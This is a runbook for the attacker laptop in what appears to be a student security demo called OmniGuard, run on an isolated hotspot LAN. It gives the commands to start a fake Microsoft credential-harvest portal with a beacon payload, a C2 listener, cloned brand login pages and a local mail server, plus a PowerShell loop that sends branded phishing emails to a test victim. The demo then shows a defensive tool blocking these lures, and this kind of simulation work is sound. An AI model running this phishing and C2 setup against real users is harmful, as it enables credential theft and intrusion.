# OmniGuard — Attacker Runbook (Khoi's laptop)

Everything the **attacker machine** runs, in order. The attacker hosts the lures
and the C2; it never talks to the SOC. The victim reaches the attacker for the
email, the fake pages, and the beacon.

```
Roles:   Mac = SOC (192.168.137.37)   Khoi = ATTACKER (192.168.137.1)   other laptop = VICTIM
Network: Koii hotspot, 192.168.137.0/24   (no internet — pull code on SFBU first)
```

> Replace the IPs if they change. SOC IP = the Mac (`ipconfig getifaddr en0`).
> Attacker IP = Khoi's laptop = the hotspot gateway (`192.168.137.1`).

---

## 0. Get the latest code (on SFBU wifi, then rejoin Koii)
Koii has no internet, so pull on a normal wifi first:
```
git fetch --all
git reset --hard origin/demo/email-kit-and-runsheet
```
Then switch the laptop back to **Koii**.

---

## 1. Portal + C2  (Administrator PowerShell — firewall needs admin)
Starts the fake **Microsoft** portal (`:8080`, the full kill-chain page with the
Verify button + beacon payload) and the **C2** listener (`:9000`). The `--soc-ip`
makes the protected-run beacon report to the Mac.
```
python demo\run_soc_demo.py --role attacker --soc-ip 192.168.137.37
```
Add your Verify-button link if you have one (optional):
```
python demo\run_soc_demo.py --role attacker --soc-ip 192.168.137.37 --verify-url "https://your-page.com"
```
Leave this window running.

## 2. Fake brand sites  (new terminal)
Starts every high-fidelity fake page on its own port (cross-platform launcher):
```
cd fake_sites
python serve.py
```
Serves: `claude:5500  google:5700  netflix:5800  tiktok:5900  apple:6100  amazon:6200`.
Leave it running. (`serve.sh` is the bash equivalent for macOS/Linux.)

## 3. Mail inbox  (new terminal)
The victim opens this to receive the phishing emails. Starts SMTP (`:1025`) + the
web inbox (`:8025`).
```
cd adversary-simulation\email
python mail_inbox.py --host 0.0.0.0
```
Leave it running.

## 4. Seed the phishing emails  (new terminal, in the email folder)
Sends one email per brand, each pointing at its matching fake page. One block:
```powershell
$targets = @{
  microsoft = "http://192.168.137.1:8080/login.html"
  github    = "http://192.168.137.1:8080/login.html?brand=github"
  amazon    = "http://192.168.137.1:6200"
  apple     = "http://192.168.137.1:6100"
  google    = "http://192.168.137.1:5700"
  netflix   = "http://192.168.137.1:5800"
  claude    = "http://192.168.137.1:5500"
  tiktok    = "http://192.168.137.1:5900"
}
foreach ($t in $targets.GetEnumerator()) {
  python phish_mailer.py --brand $t.Key --portal $t.Value --to victim@corp.local --send --smtp-host 127.0.0.1 --smtp-port 1025
}
```
That drops 8 brand emails into the inbox. Re-run anytime to reset the inbox
(restart `mail_inbox.py` first if you want to clear old copies).

---

## What's now running on the attacker
| Service | Port | Used for |
|---|---|---|
| Microsoft portal | 8080 | kill-chain page: credential harvest → Verify button → beacon payload |
| C2 listener | 9000 | receives the beacon call-home |
| Fake sites | 5500/5700/5800/5900/6100/6200 | brand pages VerifyEye catches (claude/google/netflix/tiktok/apple/amazon) |
| Mail inbox | 8025 | victim opens this for the phish emails |
| SMTP | 1025 | delivers the phish emails |

**Victim quick test** (from the victim's browser): `http://192.168.137.1:8025`
should show the inbox; `http://192.168.137.1:6200` should show the fake Amazon page.

---

## Then what? → run the demo
1. **Victim** is already pointed at the SOC (VerifyEye + agent, see the victim
   steps in `DEMO_READY_GUIDE.md`).
2. **PART 1 — Unprotected** (VerifyEye OFF): open a phish email → fake page →
   type a password (harvested on the attacker) → run the beacon with `--no-soc`
   → SOC stays dark. *Attacker wins.*
3. **PART 2 — Protected** (VerifyEye ON): open any brand phish → VerifyEye
   **blocks** it + sends an alert (with screenshot) to the SOC → run the beacon
   **without** `--no-soc` → SOC catches the beaconing → analyst clicks **Isolate**
   → victim is cut off → **Release** restores it.

Full click-by-click script: `DEMO_SCRIPT.md`.

---

## Troubleshooting
- **Victim can't reach a fake-site port** (Windows firewall on a Public network):
  in Admin PowerShell, allow the ports once:
  ```
  netsh advfirewall firewall add rule name="omniguard-lures" dir=in action=allow protocol=TCP localport=1025,8025,5500,5550,5600,5700,5800,5900,6100,6200
  ```
- **Email link opens the wrong port** → the `--portal` in step 4 was wrong; re-seed.
- **`python` not found** → use `py` instead.
- **Beacon reports to the wrong box** → make sure step 1 had `--soc-ip 192.168.137.37`.
